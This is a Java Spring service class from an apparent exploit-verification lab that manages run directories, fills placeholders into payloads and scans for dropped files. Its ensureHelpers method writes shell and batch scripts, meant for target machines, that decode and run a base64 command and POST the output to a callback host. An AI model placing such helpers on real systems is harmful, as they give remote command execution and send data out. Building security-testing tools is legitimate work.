package com.vuln.session;

import com.vuln.config.LabPaths;
import com.vuln.config.LabProperties;
import org.springframework.beans.factory.annotation.Value;
import org.springframework.stereotype.Component;

import javax.annotation.PostConstruct;
import java.io.IOException;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.*;
import java.nio.file.attribute.PosixFilePermission;
import java.security.MessageDigest;
import java.util.*;
import java.util.concurrent.ThreadLocalRandom;
import java.util.stream.Stream;

/**
 * 会话/运行级工作目录管理：所有验证产物都落在
 * {storageRoot}/sessions/{sid}/runs/{rid}/，绝不写固定路径。
 */
@Component
public class WorkspaceService {

    private static final java.util.regex.Pattern LEGACY =
            java.util.regex.Pattern.compile("(?i)(file:///)?[^\"'\\s]*?poc-temp[/\\\\]+(write|read)");

    private final Path root;
    private final String callbackBase;
    private final String projectRoot;

    public WorkspaceService(LabProperties props, LabPaths labPaths) {
        String configured = props.getStorageRoot();
        if (configured == null || configured.trim().isEmpty()) {
            this.root = labPaths.root().resolve("poc-temp").normalize();
        } else {
            this.root = Paths.get(configured).toAbsolutePath().normalize();
        }
        String cb = props.getCallbackBase();
        this.callbackBase = (cb == null || cb.trim().isEmpty()) ? "" : cb.trim();
        this.projectRoot = labPaths.root().toString().replace('\\', '/');
    }

    @Value("${server.port:7070}")
    private int port;

    public Path root() {
        try {
            Files.createDirectories(root);
        } catch (IOException ignore) {
        }
        return root;
    }

    public Path sessionDir(String sid) {
        return root().resolve("sessions").resolve(sid).normalize();
    }

    public Path runDir(String sid, String rid) {
        return sessionDir(sid).resolve("runs").resolve(rid).normalize();
    }

    public Path outDir(String sid, String rid) { return runDir(sid, rid).resolve("out"); }
    public Path readDir(String sid, String rid) { return runDir(sid, rid).resolve("read"); }
    public Path webrootDir(String sid, String rid) { return runDir(sid, rid).resolve("webroot"); }

    public String newRunId() {
        return "r" + System.currentTimeMillis() + "-" + Long.toHexString(ThreadLocalRandom.current().nextLong() & 0xffffffffL);
    }

    public Path prepare(String sid, String rid) throws IOException {
        Path dir = runDir(sid, rid);
        Files.createDirectories(dir.resolve("in"));
        Files.createDirectories(dir.resolve("out"));
        Files.createDirectories(dir.resolve("read"));
        Files.createDirectories(dir.resolve("webroot"));
        Files.createDirectories(dir.resolve("logs"));
        return dir;
    }

    /** 把 payload 中的占位符替换成本次运行的真实路径。 */
    public String renderPayload(String payload, String sid, String rid) {
        if (payload == null) return "";
        Path dir = runDir(sid, rid);
        String base = callbackBase.isEmpty() ? ("http://127.0.0.1:" + port) : callbackBase;
        String out = dir.resolve("out").toString().replace('\\', '/');
        String read = dir.resolve("read").toString().replace('\\', '/');
        String text = payload
                .replace("${RUN_DIR}", dir.toString())
                .replace("${RUN_OUT}", dir.resolve("out").toString())
                .replace("${RUN_READ}", dir.resolve("read").toString())
                .replace("${RUN_WEBROOT}", dir.resolve("webroot").toString())
                .replace("${PROJECT_DIR}", projectRoot)
                .replace("${CALLBACK}", base);
        // 兼容历史 payload：把固定 poc-temp/write、poc-temp/read（含绝对/相对/file:/// 形式）改写为本次运行目录
        java.util.regex.Matcher m = LEGACY.matcher(text);
        StringBuffer sb = new StringBuffer();
        while (m.find()) {
            boolean isUrl = m.group(1) != null;
            boolean isWrite = "write".equalsIgnoreCase(m.group(2));
            String repl = (isUrl ? "file:///" : "") + (isWrite ? out : read);
            m.appendReplacement(sb, java.util.regex.Matcher.quoteReplacement(repl));
        }
        m.appendTail(sb);
        return sb.toString();
    }

    public long size(Path p) {
        if (p == null || !Files.exists(p)) return 0L;
        try (Stream<Path> s = Files.walk(p)) {
            return s.filter(Files::isRegularFile).mapToLong(f -> {
                try { return Files.size(f); } catch (IOException e) { return 0L; }
            }).sum();
        } catch (IOException e) {
            return 0L;
        }
    }

    /** 扫描 out 与 webroot 下的产物，返回 {rel,size,sha256,preview} 列表。 */
    public List<Map<String, Object>> scan(String sid, String rid) {
        List<Map<String, Object>> list = new ArrayList<>();
        scanInto(outDir(sid, rid), list);
        scanInto(webrootDir(sid, rid), list);
        return list;
    }

    private void scanInto(Path base, List<Map<String, Object>> list) {
        if (base == null || !Files.exists(base)) return;
        try (Stream<Path> s = Files.walk(base)) {
            s.filter(Files::isRegularFile).forEach(f -> {
                try {
                    Map<String, Object> m = new LinkedHashMap<>();
                    m.put("rel", base.relativize(f).toString().replace('\\', '/'));
                    m.put("size", Files.size(f));
                    m.put("sha256", sha256(f));
                    m.put("preview", preview(f));
                    list.add(m);
                } catch (IOException ignore) {
                }
            });
        } catch (IOException ignore) {
        }
    }

    private String sha256(Path f) {
        try (InputStream in = Files.newInputStream(f)) {
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) > 0) md.update(buf, 0, n);
            StringBuilder sb = new StringBuilder();
            for (byte b : md.digest()) sb.append(String.format("%02x", b));
            return sb.toString();
        } catch (Exception e) {
            return "";
        }
    }

    private String preview(Path f) {
        try {
            long size = Files.size(f);
            if (size > 8192) return "";
            byte[] data = Files.readAllBytes(f);
            String s = new String(data, StandardCharsets.UTF_8);
            s = s.replaceAll("[\\p{Cntrl}&&[^\\r\\n\\t]]", ".");
            if (s.length() > 240) s = s.substring(0, 240) + "…";
            return s;
        } catch (Exception e) {
            return "";
        }
    }

    /** 安全删除：只允许删除 root 之下的路径。 */
    public boolean delete(Path p) {
        if (p == null) return false;
        Path n = p.toAbsolutePath().normalize();
        if (!n.startsWith(root)) return false;
        if (!Files.exists(n)) return true;
        try (Stream<Path> s = Files.walk(n)) {
            s.sorted(Comparator.reverseOrder()).forEach(x -> {
                try { Files.deleteIfExists(x); } catch (IOException ignore) {}
            });
            return true;
        } catch (IOException e) {
            return false;
        }
    }

    /** 生成命令回显 helper 脚本（部署到目标机后，命令执行链调用即可回传 stdout）。 */
    @PostConstruct
    public void ensureHelpers() {
        try {
            Path bin = root().resolve("bin");
            Files.createDirectories(bin);
            Path sh = bin.resolve("lab-verify.sh");
            String shBody = "#!/bin/sh\n"
                    + "# lab helper: $1=sid $2=base64(cmd) $3=callbackBase\n"
                    + "SID=\"$1\"; CMD64=\"$2\"; CB=\"$3\"\n"
                    + "CMD=$(printf '%s' \"$CMD64\" | base64 -d 2>/dev/null)\n"
                    + "if [ -z \"$CMD\" ]; then CMD=id; fi\n"
                    + "OUT=$(/bin/sh -c \"$CMD\" 2>&1)\n"
                    + "curl -s -X POST --data-binary \"$OUT\" \"$CB/api/verify/output?sid=$SID\" >/dev/null 2>&1\n";
            Files.write(sh, shBody.getBytes(StandardCharsets.UTF_8));
            try {
                Set<PosixFilePermission> perms = new HashSet<>();
                perms.add(PosixFilePermission.OWNER_READ);
                perms.add(PosixFilePermission.OWNER_WRITE);
                perms.add(PosixFilePermission.OWNER_EXECUTE);
                perms.add(PosixFilePermission.GROUP_READ);
                perms.add(PosixFilePermission.GROUP_EXECUTE);
                Files.setPosixFilePermissions(sh, perms);
            } catch (UnsupportedOperationException ignore) {
                // Windows 忽略
            }
            Path cmd = bin.resolve("lab-verify.cmd");
            String cmdBody = "@echo off\r\n"
                    + "set SID=%1\r\n"
                    + "set CMD64=%2\r\n"
                    + "set CB=%3\r\n"
                    + "powershell -NoProfile -Command \"$c=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('%CMD64%')); $o=(iex $c 2>&1 | Out-String); Invoke-RestMethod -Method Post -Uri ('%CB%/api/verify/output?sid=%SID%') -Body $o\" >nul 2>&1\r\n";
            Files.write(cmd, cmdBody.getBytes(StandardCharsets.UTF_8));
        } catch (IOException e) {
            // 脚本生成失败不影响主流程
        }
    }

    /** 扫描指定目录下“运行开始之后被修改”的文件（用于全局 webroot 的 JSP 落地检测）。 */
    public List<Map<String, Object>> scanRecent(Path base, long sinceMillis, String prefix) {
        List<Map<String, Object>> list = new ArrayList<>();
        if (base == null || !Files.exists(base)) return list;
        try (Stream<Path> s = Files.walk(base)) {
            s.filter(Files::isRegularFile).forEach(f -> {
                try {
                    if (Files.getLastModifiedTime(f).toMillis() < sinceMillis - 500) return;
                    Map<String, Object> m = new LinkedHashMap<>();
                    m.put("rel", prefix + base.relativize(f).toString().replace('\\', '/'));
                    m.put("size", Files.size(f));
                    m.put("sha256", sha256(f));
                    m.put("preview", preview(f));
                    list.add(m);
                } catch (IOException ignore) {
                }
            });
        } catch (IOException ignore) {
        }
        return list;
    }

    public Path helperSh() {
        return root().resolve("bin").resolve("lab-verify.sh");
    }

    public Path helperCmd() {
        return root().resolve("bin").resolve("lab-verify.cmd");
    }
}
